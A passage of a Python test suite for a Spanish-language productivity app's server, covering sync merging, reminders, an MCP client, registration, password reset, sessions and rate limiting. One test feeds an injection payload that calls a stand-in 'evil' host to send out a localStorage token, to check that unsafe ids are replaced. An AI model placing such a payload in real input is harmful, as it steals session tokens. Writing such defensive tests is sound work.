    pc = {"id": "h1", "name": "Agua", "updatedAt": T2,
          "marks": {"2026-01-01": {"done": True, "at": T2}, "2026-01-02": {"done": False, "at": T1}}}
    for primero, segundo in ((movil, pc), (pc, movil)):
        visto = api.call("POST", "/api/sync", {"wipe": True}, headers={"X-Confirm-Wipe": "BORRAR-TODO"})[1]["wipedAt"]
        api.call("POST", "/api/sync", {"wipeSeen": visto, "modulos": {"habits": [primero]}})
        marks = api.call("POST", "/api/sync", {"wipeSeen": visto, "modulos": {"habits": [segundo]}})[1]["modulos"]["habits"][0]["marks"]
        assert marks == {"2026-01-01": {"done": True, "at": T2}, "2026-01-02": {"done": True, "at": T3}}


def test_modulos_ignora_lo_no_valido_y_separa_cuentas(api):
    api.login()
    basura = {"secretos": [{"id": "x", "updatedAt": T1}], "people": ["texto", {"sin": "id"}, {"id": "p1", "name": "Ana", "ownerId": 99, "_interno": 1}],
              "expenses": [{"id": "g1", "amount": 65, "note": "x", "extra": "x" * 50000}]}
    data = api.call("POST", "/api/sync", {"modulos": basura})[1]["modulos"]
    assert set(data) == {"habits", "people", "expenses", "energy", "events", "lienzo", "finance", "favorites", "cierres", "avisos"}
    assert data["expenses"] == [], "un documento enorme no se guarda"
    assert len(data["people"]) == 1 and "ownerId" not in data["people"][0] and "_interno" not in data["people"][0]
    assert data["people"][0]["updatedAt"], "sin fecha se le pone la del servidor"
    assert api.call("POST", "/api/sync", {"modulos": "no es un objeto"})[0] == 200
    # Otra cuenta no ve nada y puede usar el mismo id
    db = api.db
    otra =db.execute("INSERT INTO users(username, password_hash) VALUES ('beto', 'x')").lastrowid
    from server.store import Store
    store = Store(db)
    assert store.list_modulos(otra)["people"] == []
    store.save_modulos(otra, {"people": [{"id": "p1", "name": "Otra Ana", "updatedAt": T3}]})
    assert api.call("GET", "/api/sync")[1]["modulos"]["people"][0]["name"] == "Ana"
    assert store.list_modulos(otra)["people"][0]["name"] == "Otra Ana"


def test_avisos_de_habitos_se_sustituyen_y_no_salen_si_ya_esta_hecho(api):
    api.login()
    now_ms = int(time.time() * 1000)
    aviso = lambda n, at: {"taskId": f"habito:h1:2026-11-29:{n}", "title": "Pastilla", "body": "x", "sendAt": at}  # noqa: E731
    url = "/api/push/reminders/replace"
    api.call("POST", "/api/push/reminders", {"title": "Otro", "taskId": "t9", "sendAt": now_ms + 60000})
    assert api.call("POST", url, {"prefix": "habito:", "reminders": [aviso(0, now_ms + 60000), aviso(1, now_ms + 90000)]})[1] == {"scheduled": 2}
    assert len(api.call("GET", "/api/push/reminders")[1]) == 3
    # Con uno no válido no cambia nada; otros prefijos se rechazan
    assert api.call("POST", url, {"prefix": "habito:", "reminders": [{"taskId": "t9", "title": "x", "sendAt": now_ms}]})[0] == 400
    assert api.call("POST", url, {"prefix": "", "reminders": []})[0] == 400
    assert len(api.call("GET", "/api/push/reminders")[1]) == 3
    api.call("POST", url, {"prefix": "habito:", "reminders": []})
    assert [r["taskId"] for r in api.call("GET", "/api/push/reminders")[1]] == ["t9"]

    # Vencido pero confirmado desde otro dispositivo: no se envía
    enviados = []
    api.ctx.push.send_to_user = lambda uid, title, body, url=None, tag=None, **_: enviados.append((title, url))
    mark = {"2026-11-29": {"done": True, "at": "2026-11-29T09:00:00Z"}}
    api.call("POST", url, {"prefix": "habito:", "reminders": [aviso(0, now_ms - 1000)]})
    api.ctx.push.dispatch_due()
    assert enviados == [("⏰ Pastilla", "./index.html#ahora")]
    api.call("POST", "/api/sync", {"modulos": {"habits": [{"id": "h1", "name": "Pastilla", "updatedAt": "2026-11-29T09:00:00Z", "marks": mark}]}})
    api.call("POST", url, {"prefix": "habito:", "reminders": [aviso(1, now_ms - 1000)]})
    api.ctx.push.dispatch_due()
    assert len(enviados) == 1

    # Varias horas: cada toma tiene su aviso y solo se calla la toma ya hecha
    toma = lambda hhmm, at: {"taskId": f"habito:h2:2026-11-29:{hhmm}-0", "title": f"Agua {hhmm}", "body": "x", "sendAt": at}  # noqa: E731
    marks = {"2026-11-29@09:00": {"done": True, "at": "2026-11-29T09:01:00Z"}}
    api.call("POST", "/api/sync", {"modulos": {"habits": [{"id": "h2", "name": "Agua", "times": ["09:00", "21:00"],
                                                            "updatedAt": "2026-11-29T09:01:00Z", "marks": marks}]}})
    api.call("POST", url, {"prefix": "habito:", "reminders": [toma("0900", now_ms - 1000), toma("2100", now_ms - 1000)]})
    api.ctx.push.dispatch_due()
    assert enviados[1:] == [("⏰ Agua 2100", "./index.html#ahora")]
    # El día entero marcado después (widget) calla todas las tomas
    marks["2026-11-29"] = {"done": True, "at": "2026-11-29T10:00:00Z"}
    api.call("POST", "/api/sync", {"modulos": {"habits": [{"id": "h2", "name": "Agua", "times": ["09:00", "21:00"],
                                                            "updatedAt": "2026-11-29T10:00:00Z", "marks": marks}]}})
    api.call("POST", url, {"prefix": "habito:", "reminders": [toma("2100", now_ms - 1000)]})
    api.ctx.push.dispatch_due()
    assert len(enviados) == 2

    # Servidor apagado: un aviso de hábito con más de 2 h de retraso ya no se envía
    api.call("POST", url, {"prefix": "habito:", "reminders": []})
    from datetime import datetime, timezone
    uid = api.db.one("SELECT MIN(id) AS id FROM users")["id"]
    tarde = {"taskId": "habito:h9:2026-11-29:0", "title": "Pastilla", "body": "x", "sendAt": now_ms - 3 * 3600_000}
    api.db.execute("INSERT INTO push_reminders(user_id, title, body, task_id, send_at, created_at) VALUES (?, ?, ?, ?, ?, ?)",
                   (uid, tarde["title"], "x", tarde["taskId"],
                    datetime.fromtimestamp(tarde["sendAt"] / 1000, timezone.utc).isoformat(), datetime.now(timezone.utc).isoformat()))
    api.ctx.push.dispatch_due()
    assert len(enviados) == 2


def test_notas_etiquetas_y_contexto_de_proyecto(api):
    """Fases 38 y 39: se limpian, se mezclan y quien no las manda no las borra."""
    api.login()
    api.call("POST", "/api/sync", {"notas": [_lista(labels=["#Casa", "casa", "  Súper  mercado ", 3, ""])]})
    assert api.call("POST", "/api/sync", {})[1]["notas"][0]["labels"] == ["casa", "súper mercado"]
    nota = api.call("POST", "/api/sync", {"notas": [_lista(updatedAt=T2, metaAt=T2)]})[1]["notas"][0]
    assert nota["labels"] == ["casa", "súper mercado"]
    nota = api.call("POST", "/api/sync", {"notas": [_lista(labels=[], updatedAt=T3, metaAt=T3)]})[1]["notas"][0]
    assert nota["labels"] == []
    p = {"id": "pc1", "name": "Tesis", "status": "activo", "ambito": "casa", "updatedAt": T1, "tasks": []}
    assert api.call("POST", "/api/sync", {"projects": [p]})[1]["projects"][0]["ambito"] == "casa"
    assert api.call("POST", "/api/sync", {"projects": [{**p, "ambito": "", "updatedAt": T2}]})[1]["projects"][0]["ambito"] == ""


def test_push_la_clave_privada_corresponde_a_la_publica():
    """Antes se decodificaba dos veces: fallaba o firmaba con otra clave según el azar."""
    pytest.importorskip("py_vapid")
    from server.push import WebPushSender, _b64url, generate_vapid_keys
    for _ in range(50):
        public, private = generate_vapid_keys()
        n = WebPushSender(private, "mailto:a@b.c").vapid.public_key.public_numbers()
        assert _b64url(b"" + n.x.to_bytes(32, "big") + n.y.to_bytes(32, "big")) == public


def test_agenda_avisos_y_diagnostico(api):
    """Fases 43, 45 y 48."""
    assert api.call("GET", "/api/diagnostico")[0] == 401
    api.login()
    d = api.call("GET", "/api/diagnostico")[1]
    assert set(d) == {"cifrado", "push", "dispositivos", "ia"} and d["ia"] == "local"
    ev = {"id": "ev1", "title": "Dentista", "start": "2026-01-05T10:00:00Z", "end": "2026-01-05T11:00:00Z", "updatedAt": T1}
    assert api.call("POST", "/api/sync", {"modulos": {"events": [ev]}})[1]["modulos"]["events"][0]["title"] == "Dentista"
    at = int(time.time() * 1000) + 3600_000
    uno = lambda pre: {"prefix": pre, "reminders": [{"taskId": f"{pre}x:0", "title": "a", "sendAt": at}]}  # noqa: E731
    url = "/api/push/reminders/replace"
    assert api.call("POST", url, uno("evento:"))[0] == 200
    assert api.call("POST", url, uno("habito:"))[0] == 200
    assert api.call("POST", url, {"prefix": "evento:", "reminders": []})[0] == 200
    assert [r["taskId"] for r in api.call("GET", "/api/push/reminders")[1]] == ["habito:x:0"], "un prefijo no borra el otro"
    assert api.call("POST", url, uno("persona:"))[0] == 200, "cumpleaños del módulo Personas"
    assert sorted(r["taskId"] for r in api.call("GET", "/api/push/reminders")[1]) == ["habito:x:0", "persona:x:0"]


def test_mcp_lee_y_apunta_sin_mostrar_el_baul(api):
    """Fase 52: el servidor MCP contra la API real."""
    sys.path.insert(0, str(ROOT / "scripts"))
    import mcp_hivebrain as mcp
    c = mcp.Cliente(f"http://127.0.0.1:{api.ctx_port}", "ana", "contraseña-larga")
    call = lambda n, **a: mcp.atender({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": n, "arguments": a}}, c)["result"]  # noqa: E731
    api.login()
    api.call("POST", "/api/sync", {"projects": [{"id": "p1", "name": "Tesis", "updatedAt": T1, "tasks": []},
                                                {"id": "p2", "name": "Oculto", "inBaul": True, "updatedAt": T1, "tasks": []}], "notas": [_lista()]})
    assert call("crear_tarea", proyecto="tes", titulo="Leer")["content"][0]["text"] == "Tarea creada en Tesis."
    vistas = call("ver_tareas")["content"][0]["text"]
    assert "Leer" in vistas and "Oculto" not in vistas
    assert call("crear_tarea", proyecto="Oculto", titulo="x")["isError"] is True
    assert call("soltar_pensamiento", texto=" ")["isError"] is True
    assert "isError" not in call("soltar_pensamiento", texto="idea")
    assert "isError" not in call("ver_listas") and call("ver_agenda")["content"][0]["text"] == "[]"
    c.token = "caducado"
    assert "isError" not in call("ver_tareas"), "vuelve a entrar solo"
    malo = mcp.Cliente(c.url, "ana", "mal")
    assert mcp.atender({"id": 1, "method": "tools/call", "params": {"name": "ver_tareas"}}, malo)["result"]["isError"] is True
    assert mcp.atender({"method": "notifications/initialized"}, c) is None
    assert mcp.atender({"id": 1, "method": "otro"}, c)["error"]["code"] == -32601
    assert mcp.atender([], c)["error"]["code"] == -32600
    assert len(mcp.atender({"id": 1, "method": "tools/list"}, c)["result"]["tools"]) == 6
    for url in ("http://ejemplo.com", "ftp://localhost", "http://8.8.8.8", ""):
        with pytest.raises(mcp.ToolError):
            mcp.comprobar_url(url)


def test_ids_peligrosos_se_sustituyen(api):
    api.login()
    malo = "x');fetch('//evil?'+localStorage.t)//"
    status, item, _ = api.call("POST", "/api/pensadero", {"id": malo, "content": "hola"})
    assert status == 201 and item["id"] != malo
    _, p, _ = api.call("POST", "/api/projects", {"id": malo, "name": "P", "tasks": [{"id": "<img>", "title": "t"}]})
    assert p["id"] != malo
    api.call("POST", "/api/sync", {"notas": [{"id": "n1", "kind": "lista", "title": "L", "items": [{"id": "a'b", "text": "x"}, {"id": "ok-1", "text": "y"}]}]})
    nota = [n for n in api.call("GET", "/api/notas")[1] if n["id"] == "n1"][0]
    assert [i["id"] for i in nota["items"]] == ["ok-1"]
    assert all(t["id"] != "<img>" for t in api.call("GET", f"/api/projects/{p['id']}")[1].get("tasks", []))


def test_correo_solo_para_el_dueno_y_limite_de_ia(api):
    api.db.execute("INSERT INTO users(username, password_hash) VALUES ('bea', ?)", (auth_mod.hash_password("clave-de-bea"),))
    api.login("bea", "clave-de-bea")
    assert api.call("GET", "/api/nexus/mail/status")[0] == 403
    assert api.call("POST", "/api/nexus/mail/schedule", {"recipient": "x@malo.com"})[0] == 403
    api.ctx.ai_limiter.per_minute = 2
    codigos = [api.call("POST", "/api/nexus/thought", {"text": "hola"})[0] for _ in range(3)]
    assert codigos[:2] == [200, 200] and codigos[2] == 429
    api.login()
    assert api.call("GET", "/api/nexus/mail/status")[0] == 200


def test_login_limitado_tambien_por_cuenta(api):
    # Ataque repartido: 5 fallos con la cuenta desde 5 IPs. Esas IPs quedan frenadas para la cuenta
    for i in range(5):
        api.call("POST", "/api/auth/login", {"username": "ana", "password": "mala"}, token=None, headers={"X-Real-IP": f"10.0.0.{i}"})
    for i in range(5):
        status, _, _ = api.call("POST", "/api/auth/login", {"username": "ana", "password": "contraseña-larga"}, token=None,
                                headers={"X-Real-IP": f"10.0.0.{i}"})
        assert status == 429
    # Una IP nueva que falla una vez pasa a estar frenada también
    assert api.call("POST", "/api/auth/login", {"username": "ana", "password": "mala"}, token=None, headers={"X-Real-IP": "10.0.0.50"})[0] == 401
    assert api.call("POST", "/api/auth/login", {"username": "ana", "password": "contraseña-larga"}, token=None,
                    headers={"X-Real-IP": "10.0.0.50"})[0] == 429


def test_fallos_ajenos_no_dejan_fuera_al_dueno_real(api):
    # H2: antes, 5 fallos de cualquiera con tu usuario daban 429 a tu contraseña buena desde tu propia IP
    for i in range(5):
        api.call("POST", "/api/auth/login", {"username": "ana", "password": "mala"}, token=None, headers={"X-Real-IP": f"10.0.3.{i}"})
    status, body, _ = api.call("POST", "/api/auth/login", {"username": "ana", "password": "contraseña-larga"}, token=None,
                               headers={"X-Real-IP": "10.0.9.9"})
    assert status == 200 and body["token"]


def test_cuentas_registro_recuperar_sesiones_y_borrar(api, monkeypatch):
    import nexus_service
    enviados = []
    monkeypatch.setattr(nexus_service.mail_manager, "enviar_sistema", lambda d, a, t: enviados.append((d, t)) or True)
    api.ctx.signup_limiter.per_minute = 100
    alta = {"username": "bea", "email": "bea@ejemplo.com", "password": "clave-larga-bea", "acceptTerms": True}
    assert api.call("GET", "/api/auth/config", token=None)[1]["registro"] == "cerrado"
    assert api.call("POST", "/api/auth/register", alta, token=None)[0] == 403
    monkeypatch.setenv("NEXUS_REGISTRO", "abierto")
    assert api.call("POST", "/api/auth/register", {**alta, "acceptTerms": False}, token=None)[0] == 400
    assert api.call("POST", "/api/auth/register", {**alta, "password": "corta"}, token=None)[0] == 400
    status, body, _ = api.call("POST", "/api/auth/register", alta, token=None)
    assert status == 201 and body["token"]
    assert api.call("POST", "/api/auth/register", alta, token=None)[0] == 400  # repetido
    # entra también con el correo
    api.login("bea@ejemplo.com", "clave-larga-bea")
    assert api.call("GET", "/api/auth/me")[1]["email"] == "bea@ejemplo.com"
    api.call("POST", "/api/projects", {"id": "pb", "name": "De Bea"})

    # el alta manda «Confirma tu correo»; se confirma con el código
    import re
    assert len(enviados) == 1 and enviados[0][0] == "bea@ejemplo.com"
    codigo = re.search(r"\): (\S+)", enviados[0][1]).group(1)
    assert api.call("POST", "/api/auth/verificar", {"token": codigo}, token=None)[0] == 200
    enviados.clear()

    # recuperar: misma respuesta exista o no; el enlace sirve una vez
    assert api.call("POST", "/api/auth/recuperar", {"email": "nadie@x.com"}, token=None)[0] == 200
    assert api.call("POST", "/api/auth/recuperar", {"email": "bea@ejemplo.com"}, token=None)[0] == 200
    assert len(enviados) == 1
    token = re.search(r"(?:#restablecer=|\): )(\S+)", enviados[0][1]).group(1)
    assert api.call("POST", "/api/auth/restablecer", {"token": token, "password": "nueva-clave-bea"}, token=None)[0] == 200
    assert api.call("POST", "/api/auth/restablecer", {"token": token, "password": "otra-clave-bea"}, token=None)[0] == 400
    assert api.call("GET", "/api/auth/me")[0] == 401  # restablecer cierra las sesiones
    api.login("bea", "nueva-clave-bea")

    # sesiones: ver y cerrar otra
    otra = api.call("POST", "/api/auth/login", {"username": "bea", "password": "nueva-clave-bea"}, token=None)[1]["token"]
    sesiones = api.call("GET", "/api/auth/sesiones")[1]
    assert len(sesiones) == 2 and sum(s["current"] for s in sesiones) == 1
    ajena = [s for s in sesiones if not s["current"]][0]
    assert api.call("DELETE", f"/api/auth/sesiones/{ajena['id']}")[0] == 204
    assert api.call("GET", "/api/auth/me", token=otra)[0] == 401

    # el dueño no puede borrar su cuenta habiendo otras; bea sí, con contraseña
    assert api.call("POST", "/api/auth/cuenta/borrar", {"password": "mala"})[0] == 400
    assert api.call("POST", "/api/auth/cuenta/borrar", {"password": "nueva-clave-bea"})[0] == 204
    assert api.db.one("SELECT COUNT(*) AS n FROM projects WHERE id = 'pb'")["n"] == 0
    assert api.db.one("SELECT COUNT(*) AS n FROM users WHERE username = 'bea'")["n"] == 0
    api.db.execute("INSERT INTO users(username, password_hash) VALUES ('carl', ?)", (auth_mod.hash_password("clave-de-carl"),))
    api.login()
    assert api.call("POST", "/api/auth/cuenta/borrar", {"password": "contraseña-larga"})[0] == 403


def test_migracion_de_una_base_antigua(tmp_path):
    import sqlite3
    viejo = tmp_path / "v1.db"
    c = sqlite3.connect(viejo)
    c.executescript("CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT NOT NULL); INSERT INTO meta VALUES ('schema_version','1');"
                    "CREATE TABLE users (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT NOT NULL UNIQUE, password_hash TEXT NOT NULL, created_at TEXT);"
                    "CREATE TABLE tokens (token_hash TEXT PRIMARY KEY, user_id INTEGER NOT NULL, expires_at TEXT NOT NULL, created_at TEXT);"
                    "INSERT INTO users(username, password_hash) VALUES ('ana', 'x');")
    c.commit(); c.close()
    db = Database(str(viejo))
    assert db.one("SELECT value FROM meta WHERE key='schema_version'")["value"] == "4"
    assert db.one("SELECT username, email FROM users")["username"] == "ana"
    Database(str(viejo))  # repetir la migración no rompe nada


def _alta_con_correo(api, monkeypatch, enviados):
    import nexus_service
    monkeypatch.setattr(nexus_service.mail_manager, "enviar_sistema", lambda d, a, t: enviados.append((d, a, t)) or True)
    monkeypatch.setenv("NEXUS_REGISTRO", "abierto")
    monkeypatch.setenv("NEXUS_PUBLIC_URL", "https://hive.ejemplo.com")
    api.ctx.signup_limiter.per_minute = 100
    alta = {"username": "dora", "email": "dora@ejemplo.com", "password": "clave-larga-dora", "acceptTerms": True}
    status, body, _ = api.call("POST", "/api/auth/register", alta, token=None)
    assert status == 201
    return body["token"]


def test_registro_manda_verificacion_y_sirve_una_vez(api, monkeypatch):
    import re
    enviados = []
    tok = _alta_con_correo(api, monkeypatch, enviados)
    assert len(enviados) == 1 and enviados[0][0] == "dora@ejemplo.com" and "onfirma tu correo" in enviados[0][1]
    assert "https://hive.ejemplo.com/#verificar=" in enviados[0][2]
    token = re.search(r"#verificar=(\S+)", enviados[0][2]).group(1)
    assert token in enviados[0][2].split("Código", 1)[1]  # el código también va en texto plano
    assert api.db.one("SELECT token_hash FROM email_verifications")["token_hash"] != token  # guardado con hash
    assert api.call("GET", "/api/auth/me", token=tok)[1]["emailVerified"] is False
    assert api.call("POST", "/api/auth/verificar", {"token": token}, token=None)[0] == 200
    assert api.call("POST", "/api/auth/verificar", {"token": token}, token=None)[0] == 400  # un solo uso
    assert api.call("GET", "/api/auth/me", token=tok)[1]["emailVerified"] is True
    # reenviar estando confirmado no manda nada
    assert api.call("POST", "/api/auth/verificar/reenviar", {}, token=tok)[0] == 200
    assert len(enviados) == 1
    # cambiar el correo lo deja sin confirmar y manda otro enlace
    assert api.call("PUT", "/api/auth/email", {"email": "dora2@ejemplo.com", "password": "clave-larga-dora"}, token=tok)[1]["emailVerified"] is False
    # el correo de antes (confirmado) recibe el aviso y el nuevo, el enlace
    assert len(enviados) == 3 and enviados[1][0] == "dora@ejemplo.com" and "cambió el correo" in enviados[1][1]
    assert "do***@ejemplo.com" in enviados[1][2] and enviados[2][0] == "dora2@ejemplo.com"


def test_verificacion_invalida_caducada_y_reenvio(api, monkeypatch):
    import re
    enviados = []
    tok = _alta_con_correo(api, monkeypatch, enviados)
    assert api.call("POST", "/api/auth/verificar", {"token": "no-existe-este-token-xx"}, token=None)[0] == 400
    assert api.call("POST", "/api/auth/verificar/reenviar", {}, token=None)[0] == 401
    assert api.call("POST", "/api/auth/verificar/reenviar", {}, token=tok)[0] == 200
    assert len(enviados) == 2 and api.db.one("SELECT COUNT(*) AS n FROM email_verifications")["n"] == 1  # el anterior se invalida
    viejo = re.search(r"#verificar=(\S+)", enviados[0][2]).group(1)
    assert api.call("POST", "/api/auth/verificar", {"token": viejo}, token=None)[0] == 400
    nuevo = re.search(r"#verificar=(\S+)", enviados[1][2]).group(1)
    api.db.execute("UPDATE email_verifications SET expires_at = '2000-01-01T00:00:00+00:00'")
    assert api.call("POST", "/api/auth/verificar", {"token": nuevo}, token=None)[0] == 400
    assert api.call("GET", "/api/auth/me", token=tok)[1]["emailVerified"] is False


def test_registro_sin_correo_configurado_no_falla(api, monkeypatch):
    import nexus_service
    monkeypatch.setenv("NEXUS_REGISTRO", "abierto")
    monkeypatch.setattr(nexus_service.mail_manager, "enviar_sistema", lambda d, a, t: False)
    alta = {"username": "eva", "email": "eva@ejemplo.com", "password": "clave-larga-eva", "acceptTerms": True}
    status, body, _ = api.call("POST", "/api/auth/register", alta, token=None)
    assert status == 201
    assert api.call("POST", "/api/auth/verificar/reenviar", {}, token=body["token"])[0] == 503


def test_recuperar_ignora_correo_sin_confirmar(api, monkeypatch):
    enviados = []
    _alta_con_correo(api, monkeypatch, enviados)
    status, body, _ = api.call("POST", "/api/auth/recuperar", {"email": "dora@ejemplo.com"}, token=None)
    assert status == 200 and body["ok"] is True  # misma respuesta genérica
    assert len(enviados) == 1  # solo el de verificación
    assert api.db.one("SELECT COUNT(*) AS n FROM password_resets")["n"] == 0


def test_migracion_de_v2_a_v3(tmp_path):
    import sqlite3
    viejo = tmp_path / "v2.db"
    c = sqlite3.connect(viejo)
    c.executescript("CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT NOT NULL); INSERT INTO meta VALUES ('schema_version','2');"
                    "CREATE TABLE users (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT NOT NULL UNIQUE, password_hash TEXT NOT NULL,"
                    " created_at TEXT, email TEXT, accepted_terms_at TEXT);"
                    "CREATE TABLE tokens (token_hash TEXT PRIMARY KEY, user_id INTEGER NOT NULL, expires_at TEXT NOT NULL, created_at TEXT, user_agent TEXT);"
                    "CREATE TABLE password_resets (token_hash TEXT PRIMARY KEY, user_id INTEGER NOT NULL, expires_at TEXT NOT NULL);"
                    "INSERT INTO users(username, password_hash, email) VALUES ('ana', 'x', 'ana@ejemplo.com');")
    c.commit(); c.close()
    db = Database(str(viejo))
    assert db.one("SELECT value FROM meta WHERE key='schema_version'")["value"] == "4"
    fila = db.one("SELECT email, email_verified_at FROM users")
    assert fila["email"] == "ana@ejemplo.com" and fila["email_verified_at"] is None
    assert db.one("SELECT COUNT(*) AS n FROM email_verifications")["n"] == 0
    Database(str(viejo))  # repetir la migración no rompe nada


def test_notas_casos_de_mezcla_compartidos():
    """Los mismos casos que tests/js/notas.test.mjs: la regla de mezcla da lo mismo en JS y en Python."""
    from server.store import merge_nota
    casos = json.loads((Path(__file__).parent / "notas_mezcla_casos.json").read_text(encoding="utf-8"))["casos"]
    for caso in casos:
        out = merge_nota(json.loads(json.dumps(caso["local"])), json.loads(json.dumps(caso["remota"])))
        for clave, valor in caso["esperado"].items():
            if clave == "items":
                got = [[i["id"], i.get("text", ""), i.get("done") is True, i.get("deleted") is True] for i in out["items"]]
                assert got == valor, caso["nombre"]
            else:
                assert out.get(clave) == valor, f'{caso["nombre"]}: {clave}'


def test_notas_limpieza_en_el_servidor(api):
    api.login()
    nota = api.call("POST", "/api/notas", _lista(color="fucsia", raro={"x": 1}, projectId="p-de-otro", inBaul="si"))[1]
    assert nota["color"] == "ninguno" and "raro" not in nota and nota["projectId"] is None and nota["inBaul"] is False
    # Quitar un pendiente borra su texto: en la sincronización solo viaja la marca
    api.call("PUT", "/api/notas/n1/items/a", {"deleted": True})
    synced = api.call("GET", "/api/sync")[1]["notas"][0]
    assert [(i["id"], i["text"], i.get("deleted", False)) for i in synced["items"]] == [("a", "", True), ("b", "Leche", False)]
    lista = _lista(id="n9")
    lista["items"][1]["deleted"] = True
    synced = api.call("POST", "/api/sync", {"notas": [lista]})[1]["notas"]
    assert next(n for n in synced if n["id"] == "n9")["items"][1]["text"] == ""


def test_notas_no_mostrar_en_el_widget(api):
    api.login()
    oculta = api.call("POST", "/api/notas", _lista(id="n7", ocultoWidget=True))[1]
    assert oculta["ocultoWidget"] is True
    assert api.call("POST", "/api/notas", _lista(id="n8", ocultoWidget="si"))[1]["ocultoWidget"] is False
    assert next(n for n in api.call("GET", "/api/notas")[1] if n["id"] == "n7")["ocultoWidget"] is True


def test_notas_tope_por_cuenta_y_limite_de_escrituras(api, monkeypatch):
    from server import store as store_mod
    api.login()
    monkeypatch.setattr(store_mod, "NOTAS_POR_CUENTA_MAX", 2)
    assert api.call("POST", "/api/notas", _lista(id="t1"))[0] == 201
    assert api.call("POST", "/api/notas", _lista(id="t2"))[0] == 201
    assert api.call("POST", "/api/notas", _lista(id="t3"))[0] == 400
    # Editar una que ya existe sigue funcionando; en el sincronizado la que sobra se ignora sin fallar
    assert api.call("POST", "/api/notas", _lista(id="t1", title="Otra"))[0] == 201
    status, data, _ = api.call("POST", "/api/sync", {"notas": [_lista(id="t4")]})
    assert status == 200 and "t4" not in [n["id"] for n in data["notas"]]
    from server.auth import UsageLimiter
    api.ctx.notas_limiter = UsageLimiter(1, 10)
    assert api.call("PUT", "/api/notas/t1/items/a", {"done": True})[0] == 200
    assert api.call("PUT", "/api/notas/t1/items/a", {"done": False})[0] == 429


def test_invitacion_vacia_no_abre_el_registro(api, monkeypatch):
    api.ctx.signup_limiter.per_minute = 100
    monkeypatch.setenv("NEXUS_REGISTRO", "invitacion")
    monkeypatch.delenv("NEXUS_INVITACION", raising=False)
    alta = {"username": "eva", "email": "eva@ejemplo.com", "password": "clave-larga-eva", "acceptTerms": True}
    assert api.call("POST", "/api/auth/register", {**alta, "invitacion": ""}, token=None)[0] == 403
    assert api.call("POST", "/api/auth/register", alta, token=None)[0] == 403
    monkeypatch.setenv("NEXUS_INVITACION", "codigo-fijo")
    assert api.call("POST", "/api/auth/register", {**alta, "invitacion": "otro"}, token=None)[0] == 403
    assert api.call("POST", "/api/auth/register", {**alta, "invitacion": "codigo-fijo"}, token=None)[0] == 201


def test_dueno_explicito_invitaciones_y_cuentas(api, monkeypatch):
    api.ctx.signup_limiter.per_minute = 100
    monkeypatch.setenv("NEXUS_REGISTRO", "invitacion")
    monkeypatch.delenv("NEXUS_INVITACION", raising=False)
    api.login()
    assert api.call("GET", "/api/auth/me")[1]["role"] == "owner"
    status, inv, _ = api.call("POST", "/api/admin/invitaciones")
    assert status == 201 and inv["code"]
    alta = {"username": "eva", "email": "eva@ejemplo.com", "password": "clave-larga-eva", "acceptTerms": True, "invitacion": inv["code"]}
    status, eva, _ = api.call("POST", "/api/auth/register", alta, token=None)
    assert status == 201
    # el código es de un solo uso
    assert api.call("POST", "/api/auth/register", {**alta, "username": "eva2", "email": "eva2@ejemplo.com"}, token=None)[0] == 403
    invs = api.call("GET", "/api/admin/invitaciones")[1]
    assert invs[0]["usedBy"] == "eva"

    # eva no es dueña: nada de administración ni correo del servidor
    assert api.call("GET", "/api/auth/me", token=eva["token"])[1]["role"] == "user"
    assert api.call("GET", "/api/admin/cuentas", token=eva["token"])[0] == 403
    assert api.call("POST", "/api/admin/invitaciones", token=eva["token"])[0] == 403

    cuentas = api.call("GET", "/api/admin/cuentas")[1]["cuentas"]
    assert [c["username"] for c in cuentas] == ["ana", "eva"]
    assert "password_hash" not in json.dumps(cuentas) and "doc" not in cuentas[1]
    eva_id = cuentas[1]["id"]
    assert api.call("POST", f"/api/admin/cuentas/{cuentas[0]['id']}/desactivar", {"disabled": True})[0] == 400  # a sí misma no

    # restablecer: código que el dueño entrega en mano
    status, reset, _ = api.call("POST", f"/api/admin/cuentas/{eva_id}/restablecer")
    assert status == 200 and reset["code"]
    assert api.call("POST", "/api/auth/restablecer", {"token": reset["code"], "password": "nueva-clave-eva"}, token=None)[0] == 200
    assert api.call("GET", "/api/auth/me", token=eva["token"])[0] == 401
    api.login("eva", "nueva-clave-eva")
    eva_token = api.token

    # desactivar cierra sus sesiones e impide entrar; reactivar lo devuelve
    api.login()
    assert api.call("POST", f"/api/admin/cuentas/{eva_id}/desactivar", {"disabled": True})[0] == 200
    assert api.call("GET", "/api/auth/me", token=eva_token)[0] == 401
    pausada = api.call("POST", "/api/auth/login", {"username": "eva", "password": "nueva-clave-eva"}, token=None)
    assert pausada[0] == 403 and "pausa" in pausada[1]["error"]  # con la contraseña correcta se explica
    assert api.call("POST", "/api/auth/login", {"username": "eva", "password": "otra-mala-xx"}, token=None)[0] == 401
    assert api.call("POST", f"/api/admin/cuentas/{eva_id}/desactivar", {"disabled": False})[0] == 200
    api.login("eva", "nueva-clave-eva")


def test_sesiones_ultimo_uso_cerrar_otras_y_renovar(api):
    from datetime import timedelta
    from server.db import iso, now
    api.login()
    otra = api.call("POST", "/api/auth/login", {"username": "ana", "password": "contraseña-larga"}, token=None)[1]["token"]
    sesiones = api.call("GET", "/api/auth/sesiones")[1]
    assert len(sesiones) == 2 and all(s["lastUsedAt"] for s in sesiones)
    assert api.call("POST", "/api/auth/sesiones/cerrar-otras")[1] == {"cerradas": 1}
    assert api.call("GET", "/api/auth/me", token=otra)[0] == 401
    assert api.call("GET", "/api/auth/me")[0] == 200

    # una sesión de 30 días que se sigue usando se alarga sola
    pronto = iso(now() + timedelta(days=3))
    api.db.execute("UPDATE tokens SET expires_at = ?", (pronto,))
    perfil = api.call("GET", "/api/auth/me")[1]
    assert perfil["expiresAt"] > int((now() + timedelta(days=29)).timestamp() * 1000)
    # una de 7 días («no recordarme») no
    corta = api.call("POST", "/api/auth/login", {"username": "ana", "password": "contraseña-larga", "remember": False}, token=None)[1]["token"]
    api.db.execute("UPDATE tokens SET expires_at = ? WHERE days = 7", (pronto,))
    assert api.call("GET", "/api/auth/me", token=corta)[1]["expiresAt"] < int((now() + timedelta(days=4)).timestamp() * 1000)


def test_login_correcto_limpia_el_contador_de_la_cuenta(api):
    for i in range(4):
        api.call("POST", "/api/auth/login", {"username": "ana", "password": "mala"}, token=None, headers={"X-Real-IP": f"10.0.1.{i}"})
    api.login()
    for i in range(4):
